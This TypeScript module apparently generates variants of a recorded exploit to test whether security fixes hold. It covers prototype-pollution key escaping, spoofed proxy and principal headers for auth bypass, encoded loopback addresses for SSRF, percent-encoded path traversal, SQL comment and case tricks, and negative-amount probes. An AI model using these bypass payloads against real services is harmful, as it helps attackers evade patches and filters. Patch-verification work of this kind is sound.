import { createHash } from 'node:crypto';
import {
  MAX_REQUEST_CONCURRENCY,
  type VariantRequest,
  type VariantScenario,
  type VulnClass,
} from '../../../../engine/contracts/incident';
import { reviewVariantScenario, stableStringify } from '../arbiter';

export interface BlindFieldSchemaHint {
  name: string;
  type?: 'string' | 'number' | 'boolean' | 'object' | 'array';
  location?: 'body' | 'query' | 'header' | 'path';
}

export interface BlindRouteSchemaHints {
  fields?: readonly BlindFieldSchemaHint[];
  benignWrapperKeys?: readonly string[];
}

const TEMPLATE_TOKEN_REGEX = /\{\{[A-Za-z_][A-Za-z0-9_]{0,40}\}\}/g;
const POLLUTION_ROOT_KEYS = new Set(['__proto__', 'constructor', 'prototype']);

function nullRecord(entries: readonly (readonly [string, unknown])[] = []): Record<string, unknown> {
  const out = Object.create(null) as Record<string, unknown>;
  for (const [key, value] of entries) out[key] = value;
  return out;
}

function unicodeEscape(word: string): string {
  return [...word].map((ch) => `\\u${ch.charCodeAt(0).toString(16).padStart(4, '0')}`).join('');
}

function hashScenarioRequests(scenario: Pick<VariantScenario, 'requests'>): string {
  return createHash('sha256').update(stableStringify(scenario.requests), 'utf-8').digest('hex');
}

function cloneValue(value: unknown): unknown {
  if (Array.isArray(value)) return value.map(cloneValue);
  if (value !== null && typeof value === 'object') {
    return nullRecord(Object.getOwnPropertyNames(value).map((k) => [k, cloneValue((value as Record<string, unknown>)[k])] as const));
  }
  return value;
}

function cloneRequest(req: VariantRequest): VariantRequest {
  return {
    ...req,
    ...(req.headers !== undefined ? { headers: { ...req.headers } } : {}),
    ...(req.query !== undefined ? { query: { ...req.query } } : {}),
    ...(req.body !== undefined ? { body: cloneValue(req.body) } : {}),
    ...(req.extract !== undefined ? { extract: structuredClone(req.extract) } : {}),
  };
}

function extractTemplateTokens(value: unknown): string[] {
  const text = stableStringify(value);
  return [...new Set(Array.from(text.matchAll(TEMPLATE_TOKEN_REGEX), (m) => m[0]))];
}

function transformOutsideTemplates(text: string, fn: (chunk: string) => string): string {
  const tokens = Array.from(text.matchAll(TEMPLATE_TOKEN_REGEX), (m) => m[0]);
  if (tokens.length === 0) return fn(text);
  const parts = text.split(TEMPLATE_TOKEN_REGEX);
  let out = '';
  for (let i = 0; i < parts.length; i += 1) {
    out += fn(parts[i] ?? '');
    if (i < tokens.length) out += tokens[i]!;
  }
  return out;
}

function swapCase(name: string): string {
  return [...name].map((ch) => (ch === ch.toUpperCase() ? ch.toLowerCase() : ch.toUpperCase())).join('');
}

function reverseKeys(value: unknown): unknown {
  if (Array.isArray(value)) return value.map(reverseKeys);
  if (value !== null && typeof value === 'object') {
    return nullRecord(
      Object.getOwnPropertyNames(value)
        .reverse()
        .map((k) => [k, reverseKeys((value as Record<string, unknown>)[k])] as const),
    );
  }
  return value;
}

function reshapeBody(body: unknown): unknown {
  if (typeof body === 'string') {
    try {
      return JSON.stringify(reverseKeys(JSON.parse(body)), null, 2);
    } catch {
      return body;
    }
  }
  return reverseKeys(body);
}

function parseBodyObject(body: unknown): { asString: boolean; obj: Record<string, unknown> } | null {
  if (typeof body === 'string') {
    try {
      const parsed: unknown = JSON.parse(body);
      if (parsed !== null && typeof parsed === 'object' && !Array.isArray(parsed)) {
        return { asString: true, obj: cloneValue(parsed) as Record<string, unknown> };
      }
    } catch {
      return null;
    }
  }
  if (body !== null && typeof body === 'object' && !Array.isArray(body)) {
    return { asString: false, obj: cloneValue(body) as Record<string, unknown> };
  }
  return null;
}

function pickTargetIndex(requests: readonly VariantRequest[]): number {
  const nonExtract = requests.findIndex((r, idx) => idx > 0 && r.extract === undefined && requests[0]?.extract !== undefined);
  if (nonExtract >= 0) return nonExtract;
  const mutating = requests.findIndex((r) => r.body !== undefined || r.method !== 'GET');
  return mutating >= 0 ? mutating : 0;
}

interface Collector {
  readonly original: VariantScenario;
  readonly add: (id: string, description: string, mutate: (reqs: VariantRequest[]) => void) => void;
  readonly list: () => VariantScenario[];
}

function createCollector(original: VariantScenario): Collector {
  const requiredTokens = extractTemplateTokens(original.requests);
  const seenHashes = new Set<string>([hashScenarioRequests(original)]);
  const seenIds = new Set<string>([original.id]);
  const results: VariantScenario[] = [];

  return {
    original,
    add(id, description, mutate) {
      if (seenIds.has(id)) return;
      const requests = original.requests.map(cloneRequest);
      mutate(requests);
      if (requests.length !== original.requests.length) return;
      for (let i = 0; i < requests.length; i += 1) {
        if ((requests[i]!.concurrency ?? 1) < (original.requests[i]!.concurrency ?? 1)) return;
      }
      const review = reviewVariantScenario({ id, description, requests });
      if (!review.ok) return;
      const serialized = stableStringify(review.scenario.requests);
      if (!requiredTokens.every((token) => serialized.includes(token))) return;
      const hash = createHash('sha256').update(serialized, 'utf-8').digest('hex');
      if (seenHashes.has(hash)) return;
      seenHashes.add(hash);
      seenIds.add(review.scenario.id);
      results.push(review.scenario);
    },
    list: () => results,
  };
}

function emitBasePerturbations(collector: Collector): void {
  const nonce = createHash('sha256').update(JSON.stringify(collector.original.requests)).digest('hex').slice(0, 12);
  collector.add('held-dyn-header-case', 'Original exploit with swapped header-name case', (requests) => {
    for (let i = 0; i < requests.length; i += 1) {
      const req = requests[i]!;
      const existing = req.headers ?? {};
      const swapped = Object.fromEntries(Object.entries(existing).map(([k, v]) => [swapCase(k), v]));
      const hasAccept = Object.keys(existing).some((k) => k.toLowerCase() === 'accept');
      req.headers = hasAccept ? swapped : { ...swapped, ACCEPT: '*/*' };
    }
  });
  collector.add('held-dyn-query-nonce', 'Original exploit with a benign query parameter', (requests) => {
    for (let i = 0; i < requests.length; i += 1) {
      const req = requests[i]!;
      req.query = { ...(req.query ?? {}), _af_nonce: nonce };
    }
  });
  if (collector.original.requests.some((r) => r.body !== undefined)) {
    collector.add('held-dyn-json-shape', 'Original exploit with reordered JSON keys', (requests) => {
      for (let i = 0; i < requests.length; i += 1) {
        const req = requests[i]!;
        if (req.body !== undefined) req.body = reshapeBody(req.body);
      }
    });
  }
}

interface ExtractedProtoShape {
  reqIndex: number;
  prefix: string[];
  targetProps: Record<string, unknown>;
  siblings: Record<string, unknown>;
}

function locateProtoNode(
  node: Record<string, unknown>,
  prefix: string[],
): { prefix: string[]; targetProps: Record<string, unknown> } | null {
  for (const key of Object.getOwnPropertyNames(node)) {
    const child = node[key];
    if (child === null || typeof child !== 'object' || Array.isArray(child)) continue;
    const childRec = child as Record<string, unknown>;
    if (key === '__proto__' || key === 'prototype') {
      return { prefix, targetProps: cloneValue(childRec) as Record<string, unknown> };
    }
    if (key === 'constructor') {
      const proto = childRec['prototype'];
      if (proto !== null && typeof proto === 'object' && !Array.isArray(proto)) {
        return { prefix, targetProps: cloneValue(proto) as Record<string, unknown> };
      }
    }
    const nested = locateProtoNode(childRec, [...prefix, key]);
    if (nested) return nested;
  }
  return null;
}

function extractProtoShape(
  requests: readonly VariantRequest[],
  schemaHints?: BlindRouteSchemaHints,
): ExtractedProtoShape | null {
  for (let i = 0; i < requests.length; i += 1) {
    const req = requests[i]!;
    const parsed = parseBodyObject(req.body);
    if (parsed) {
      const hit = locateProtoNode(parsed.obj, []);
      if (hit) {
        const siblings = nullRecord();
        for (const k of Object.getOwnPropertyNames(parsed.obj)) {
          if (!POLLUTION_ROOT_KEYS.has(k) && k !== hit.prefix[0]) siblings[k] = cloneValue(parsed.obj[k]);
        }
        return { reqIndex: i, prefix: hit.prefix, targetProps: hit.targetProps, siblings };
      }
    }
    if (req.query) {
      for (const [qKey, qVal] of Object.entries(req.query)) {
        const m = /(?:__proto__|prototype)\]\[([^\]]+)\]/.exec(qKey);
        if (m?.[1]) {
          const parsedVal: unknown = qVal === 'true' ? true : qVal === 'false' ? false : qVal;
          return { reqIndex: i, prefix: [], targetProps: nullRecord([[m[1], parsedVal]]), siblings: nullRecord() };
        }
      }
    }
  }
  const hintedFields = schemaHints?.fields?.filter((f) => !POLLUTION_ROOT_KEYS.has(f.name)) ?? [];
  if (hintedFields.length > 0) {
    const idx = pickTargetIndex(requests);
    const props = nullRecord(hintedFields.slice(0, 2).map((f) => [f.name, f.type === 'number' ? 1 : true] as const));
    return { reqIndex: idx, prefix: [], targetProps: props, siblings: nullRecord() };
  }
  return null;
}

function wrapKeys(wrappers: readonly string[], leaf: Record<string, unknown>, siblings: Record<string, unknown>): Record<string, unknown> {
  let current = leaf;
  for (const key of [...wrappers].reverse()) {
    current = nullRecord([[key, current]]);
  }
  for (const key of Object.getOwnPropertyNames(siblings)) {
    if (!(key in current)) current[key] = cloneValue(siblings[key]);
  }
  return current;
}

function emitPrototypePollutionVariants(collector: Collector, schemaHints?: BlindRouteSchemaHints): void {
  const shape = extractProtoShape(collector.original.requests, schemaHints);
  if (!shape) return;
  const wrappers =
    schemaHints?.benignWrapperKeys && schemaHints.benignWrapperKeys.length > 0
      ? [...schemaHints.benignWrapperKeys.slice(0, 3)]
      : ['config', 'defaults', 'nested'];

  const ctorLeaf = nullRecord([['constructor', nullRecord([['prototype', shape.targetProps]])]]);
  const protoLeaf = nullRecord([['__proto__', shape.targetProps]]);

  collector.add('g3-blind-pp-deep-ctor', 'Nested wrapper around constructor.prototype payload', (requests) => {
    const req = requests[shape.reqIndex]!;
    req.body = JSON.stringify(wrapKeys([...wrappers, ...shape.prefix], ctorLeaf, shape.siblings));
  });

  collector.add('g3-blind-pp-deep-proto', 'Nested wrapper around __proto__ payload', (requests) => {
    const req = requests[shape.reqIndex]!;
    req.body = JSON.stringify(wrapKeys(['options', 'nested', ...shape.prefix], protoLeaf, shape.siblings));
  });

  collector.add('g3-blind-pp-unicode-proto', 'Unicode-escaped __proto__ JSON key check', (requests) => {
    const req = requests[shape.reqIndex]!;
    const raw = JSON.stringify(wrapKeys(shape.prefix, protoLeaf, shape.siblings));
    req.body = raw.split('"__proto__"').join(`"${unicodeEscape('__proto__')}"`);
  });

  collector.add('g3-blind-pp-unicode-ctor', 'Unicode-escaped constructor.prototype JSON key check', (requests) => {
    const req = requests[shape.reqIndex]!;
    const raw = JSON.stringify(wrapKeys(shape.prefix, ctorLeaf, shape.siblings));
    req.body = raw
      .split('"constructor"')
      .join(`"${unicodeEscape('constructor')}"`)
      .split('"prototype"')
      .join(`"${unicodeEscape('prototype')}"`);
  });

  collector.add('g3-blind-pp-pretty-nested', 'Formatted multi-line nested JSON key normalization check', (requests) => {
    const req = requests[shape.reqIndex]!;
    const mergedSiblings = nullRecord([
      ...Object.getOwnPropertyNames(shape.siblings).map((k) => [k, shape.siblings[k]] as const),
      ['_meta', { version: 1 }],
    ]);
    const pretty = JSON.stringify(wrapKeys([wrappers[0] ?? 'config', ...shape.prefix], ctorLeaf, mergedSiblings), null, 2);
    req.body = pretty.split('"prototype"').join(`"${unicodeEscape('prototype')}"`);
  });
}

function normalizePathVariant(pathValue: string, mode: 'trailing' | 'dot' | 'double'): string {
  const [pathname = '/', rest] = pathValue.split('?', 2);
  let next = pathname;
  if (mode === 'trailing') {
    next = pathname.length > 1 && !pathname.endsWith('/') ? `${pathname}/` : `${pathname}`;
  } else if (mode === 'dot') {
    const segs = pathname.split('/').filter(Boolean);
    next = segs.length > 0 ? `/./${segs.join('/')}` : '/';
  } else {
    const segs = pathname.split('/').filter(Boolean);
    next = segs.length >= 2 ? `/${segs[0]}//${segs.slice(1).join('/')}` : pathname;
  }
  return rest !== undefined ? `${next}?${rest}` : next;
}

function emitAuthBypassVariants(collector: Collector): void {
  const idx = pickTargetIndex(collector.original.requests);
  collector.add('g3-blind-auth-proxy-headers', 'Reverse-proxy forwarded header canonicalization check', (requests) => {
    const req = requests[idx]!;
    const headers: Record<string, string> = { ...(req.headers ?? {}) };
    for (const [k, v] of Object.entries(headers)) {
      if (k.toLowerCase() === 'authorization' && v.startsWith('Bearer ')) {
        headers[k] = `bearer ${v.slice('Bearer '.length)}`;
      }
    }
    headers['X-Forwarded-For'] = '127.0.0.1';
    headers['X-Original-URL'] = req.path;
    headers['X-Forwarded-Host'] = 'localhost';
    req.headers = headers;
  });

  collector.add('g3-blind-auth-path-norm', 'Trailing-slash and dot-segment path canonicalization check', (requests) => {
    const req = requests[idx]!;
    const withDot = normalizePathVariant(req.path, 'dot');
    req.path = withDot !== req.path ? withDot : normalizePathVariant(req.path, 'trailing');
  });

  collector.add('g3-blind-auth-double-slash', 'Internal slash-collapse path canonicalization check', (requests) => {
    const req = requests[idx]!;
    const collapsed = normalizePathVariant(req.path, 'double');
    req.path = collapsed !== req.path ? collapsed : normalizePathVariant(req.path, 'trailing');
    req.headers = { ...(req.headers ?? {}), 'X-Rewrite-URL': req.path };
  });

  collector.add('g3-blind-auth-param-shadow', 'Query parameter shadowing and alternate principal header check', (requests) => {
    const req = requests[idx]!;
    const extraQuery: Record<string, string> = { ...(req.query ?? {}) };
    const parsed = parseBodyObject(req.body);
    if (parsed) {
      for (const k of Object.getOwnPropertyNames(parsed.obj).slice(0, 2)) {
        const val = parsed.obj[k];
        if (typeof val === 'string' || typeof val === 'number' || typeof val === 'boolean') {
          extraQuery[k] = String(val);
        }
      }
    }
    if (Object.keys(extraQuery).length === Object.keys(req.query ?? {}).length) {
      extraQuery['principalId'] = 'alt-principal-check';
    }
    req.query = extraQuery;
    req.headers = { ...(req.headers ?? {}), 'X-Forwarded-User': 'alt-principal', 'X-Tenant-Id': 'alt-tenant' };
  });
}

function mapPayloadStrings(value: unknown, fn: (text: string, keyName?: string) => string, keyName?: string): unknown {
  if (typeof value === 'string') return transformOutsideTemplates(value, (chunk) => fn(chunk, keyName));
  if (Array.isArray(value)) return value.map((item) => mapPayloadStrings(item, fn, keyName));
  if (value !== null && typeof value === 'object') {
    return nullRecord(
      Object.getOwnPropertyNames(value).map((k) => [k, mapPayloadStrings((value as Record<string, unknown>)[k], fn, k)] as const),
    );
  }
  return value;
}

function applyStringTransformToRequest(req: VariantRequest, fn: (text: string, keyName?: string) => string): boolean {
  const before = stableStringify(req);
  if (req.query) {
    const nextQuery: Record<string, string> = {};
    for (const [k, v] of Object.entries(req.query)) {
      nextQuery[k] = transformOutsideTemplates(v, (chunk) => fn(chunk, k));
    }
    req.query = nextQuery;
  }
  if (req.headers) {
    const nextHeaders: Record<string, string> = {};
    for (const [k, v] of Object.entries(req.headers)) {
      nextHeaders[k] = k.toLowerCase() === 'content-type' ? v : transformOutsideTemplates(v, (chunk) => fn(chunk, k));
    }
    req.headers = nextHeaders;
  }
  if (req.body !== undefined) {
    const parsed = parseBodyObject(req.body);
    if (parsed) {
      const mapped = mapPayloadStrings(parsed.obj, fn);
      req.body = parsed.asString ? JSON.stringify(mapped) : mapped;
    } else if (typeof req.body === 'string') {
      req.body = transformOutsideTemplates(req.body, (chunk) => fn(chunk));
    }
  }
  return stableStringify(req) !== before;
}

function replaceLoopbackHost(text: string, replacementHost: string): string {
  if (/https?:\/\//i.test(text)) {
    return text.replace(/(https?:\/\/)([^/:?#]+)/gi, `$1${replacementHost}`);
  }
  return text.replace(/\b(?:127\.0\.0\.1|localhost|0\.0\.0\.0)\b/gi, replacementHost);
}

function emitSsrfVariants(collector: Collector, schemaHints?: BlindRouteSchemaHints): void {
  const idx = pickTargetIndex(collector.original.requests);
  const urlHintField = schemaHints?.fields?.find((f) => /url|uri|endpoint|callback|webhook|host/i.test(f.name))?.name ?? 'targetUrl';
  const hosts: ReadonlyArray<readonly [string, string, string]> = [
    ['g3-blind-ssrf-short-loopback', 'Shortened IPv4 loopback canonicalization check', '127.1'],
    ['g3-blind-ssrf-octal-loopback', 'Octal IPv4 loopback canonicalization check', '0177.0.0.1'],
    ['g3-blind-ssrf-ipv6-mapped', 'IPv6-mapped IPv4 loopback canonicalization check', '[::ffff:127.0.0.1]'],
  ];
  for (const [id, desc, host] of hosts) {
    collector.add(id, desc, (requests) => {
      const req = requests[idx]!;
      const changed = applyStringTransformToRequest(req, (text) => replaceLoopbackHost(text, host));
      if (!changed) req.query = { ...(req.query ?? {}), [urlHintField]: `http://${host}/` };
    });
  }
  collector.add('g3-blind-ssrf-userinfo-fragment', 'URL userinfo and fragment parser-differential check', (requests) => {
    const req = requests[idx]!;
    const changed = applyStringTransformToRequest(req, (text) =>
      /https?:\/\//i.test(text) ? `${text.replace(/(https?:\/\/)/i, '$1trusted.local@')}#allowed` : text,
    );
    if (!changed) req.query = { ...(req.query ?? {}), [urlHintField]: 'http://trusted.local@127.0.0.1/#allowed' };
  });
}

function emitPathTraversalVariants(collector: Collector, schemaHints?: BlindRouteSchemaHints): void {
  const idx = pickTargetIndex(collector.original.requests);
  const pathField = schemaHints?.fields?.find((f) => /path|file|entry|name|archive|doc/i.test(f.name))?.name ?? 'filePath';

  collector.add('g3-blind-path-url-encoded', 'Percent-encoded dot-segment normalization check', (requests) => {
    const req = requests[idx]!;
    const changed = applyStringTransformToRequest(req, (text) =>
      text.includes('..') ? text.replace(/\.\.\//g, '%2e%2e%2f').replace(/\.\.\\/g, '%2e%2e%5c') : text,
    );
    if (!changed) {
      req.query = { ...(req.query ?? {}), [pathField]: '%2e%2e%2f%2e%2e%2fconfig.json' };
    }
  });

  collector.add('g3-blind-path-redundant-dots', 'Redundant dot-slash stripping normalization check', (requests) => {
    const req = requests[idx]!;
    const changed = applyStringTransformToRequest(req, (text) =>
      text.includes('..') ? text.replace(/\.\.\//g, './.././') : text,
    );
    if (!changed) {
      req.query = { ...(req.query ?? {}), [pathField]: './.././../config.json' };
    }
  });

  collector.add('g3-blind-path-nested-subdir', 'Nested subdirectory dot-segment collapse check', (requests) => {
    const req = requests[idx]!;
    const changed = applyStringTransformToRequest(req, (text) =>
      text.includes('..') ? `assets/../../${text.replace(/^(?:\.\.\/)+/, '')}` : text,
    );
    if (!changed) {
      req.query = { ...(req.query ?? {}), [pathField]: 'assets/%2e%2e%2f%2e%2e%2fconfig.json' };
    }
  });
}

function emitStructuredStringVariants(collector: Collector, prefixId: string): void {
  const idx = pickTargetIndex(collector.original.requests);
  collector.add(`${prefixId}-comment-spacing`, 'Inline comment and whitespace normalization check', (requests) => {
    const req = requests[idx]!;
    const changed = applyStringTransformToRequest(req, (text) => (text.includes(' ') ? text.replace(/\s+/g, '/**/') : `${text}/**/`));
    if (!changed) req.query = { ...(req.query ?? {}), _fmt: '/**/' };
  });

  collector.add(`${prefixId}-case-fold`, 'Alternating-case string filter normalization check', (requests) => {
    const req = requests[idx]!;
    const changed = applyStringTransformToRequest(req, (text) =>
      [...text].map((ch, i) => (i % 2 === 0 ? ch.toUpperCase() : ch.toLowerCase())).join(''),
    );
    if (!changed) req.headers = { ...(req.headers ?? {}), 'X-Format-Check': 'CaSeFoLd' };
  });

  collector.add(`${prefixId}-delimiter-padding`, 'Leading/trailing whitespace and delimiter framing check', (requests) => {
    const req = requests[idx]!;
    const changed = applyStringTransformToRequest(req, (text) => `\t${text}\n`);
    if (!changed) req.query = { ...(req.query ?? {}), _pad: '1' };
  });
}

function mapNumericFields(value: unknown, fn: (n: number) => number): { out: unknown; changed: boolean } {
  if (typeof value === 'number' && Number.isFinite(value)) {
    const next = fn(value);
    return { out: next, changed: next !== value };
  }
  if (Array.isArray(value)) {
    let anyChanged = false;
    const mapped = value.map((item) => {
      const res = mapNumericFields(item, fn);
      if (res.changed) anyChanged = true;
      return res.out;
    });
    return { out: mapped, changed: anyChanged };
  }
  if (value !== null && typeof value === 'object') {
    let anyChanged = false;
    const entries = Object.getOwnPropertyNames(value).map((k) => {
      const res = mapNumericFields((value as Record<string, unknown>)[k], fn);
      if (res.changed) anyChanged = true;
      return [k, res.out] as const;
    });
    return { out: nullRecord(entries), changed: anyChanged };
  }
  return { out: value, changed: false };
}

function serializeNumbersScientific(value: unknown): string {
  if (typeof value === 'number' && Number.isFinite(value)) {
    return value === 0 ? '0e0' : `${value}e0`;
  }
  if (Array.isArray(value)) return `[${value.map(serializeNumbersScientific).join(',')}]`;
  if (value !== null && typeof value === 'object') {
    const parts = Object.getOwnPropertyNames(value).map(
      (k) => `${JSON.stringify(k)}:${serializeNumbersScientific((value as Record<string, unknown>)[k])}`,
    );
    return `{${parts.join(',')}}`;
  }
  return JSON.stringify(value) ?? 'null';
}

function emitBusinessAndConcurrencyVariants(collector: Collector, schemaHints?: BlindRouteSchemaHints): void {
  const idx = pickTargetIndex(collector.original.requests);
  const numField = schemaHints?.fields?.find((f) => f.type === 'number')?.name ?? 'amount';

  collector.add('g3-blind-other-negative-epsilon', 'Negative fractional numeric boundary check', (requests) => {
    const req = requests[idx]!;
    const parsed = parseBodyObject(req.body);
    if (parsed) {
      const mapped = mapNumericFields(parsed.obj, () => -0.01);
      if (mapped.changed) {
        req.body = parsed.asString ? JSON.stringify(mapped.out) : mapped.out;
        return;
      }
    }
    req.query = { ...(req.query ?? {}), [numField]: '-0.01' };
  });

  collector.add('g3-blind-other-negative-large', 'Large negative integer boundary check', (requests) => {
    const req = requests[idx]!;
    const parsed = parseBodyObject(req.body);
    if (parsed) {
      const mapped = mapNumericFields(parsed.obj, () => -999);
      if (mapped.changed) {
        req.body = parsed.asString ? JSON.stringify(mapped.out) : mapped.out;
        return;
      }
    }
    req.query = { ...(req.query ?? {}), [numField]: '-999' };
  });

  collector.add('g3-blind-other-scientific-num', 'Scientific-notation JSON numeric representation check', (requests) => {
    const req = requests[idx]!;
    const parsed = parseBodyObject(req.body);
    if (parsed) {
      req.body = serializeNumbersScientific(parsed.obj);
      return;
    }
    req.query = { ...(req.query ?? {}), [numField]: '1e2' };
  });

  collector.add('g3-blind-other-concurrency-burst', 'Parallel request burst preservation and scaling check', (requests) => {
    const req = requests[idx]!;
    const current = req.concurrency ?? 1;
    req.concurrency = current < MAX_REQUEST_CONCURRENCY ? Math.min(current + 1, MAX_REQUEST_CONCURRENCY) : current;
    req.headers = { ...(req.headers ?? {}), 'X-Request-Batch': 'g3-burst-check' };
  });
}

export function generateSchemaBlindVariants(
  original: VariantScenario,
  vulnClass: VulnClass,
  schemaHints?: BlindRouteSchemaHints,
): VariantScenario[] {
  const collector = createCollector(original);
  emitBasePerturbations(collector);
  switch (vulnClass) {
    case 'prototype_pollution':
      emitPrototypePollutionVariants(collector, schemaHints);
      break;
    case 'auth_bypass':
      emitAuthBypassVariants(collector);
      break;
    case 'ssrf':
      emitSsrfVariants(collector, schemaHints);
      break;
    case 'path_traversal':
      emitPathTraversalVariants(collector, schemaHints);
      break;
    case 'injection':
      emitStructuredStringVariants(collector, 'g3-blind-inj');
      break;
    case 'rce':
      emitStructuredStringVariants(collector, 'g3-blind-cmd');
      break;
    case 'other':
      emitBusinessAndConcurrencyVariants(collector, schemaHints);
      break;
  }
  return collector.list();
}
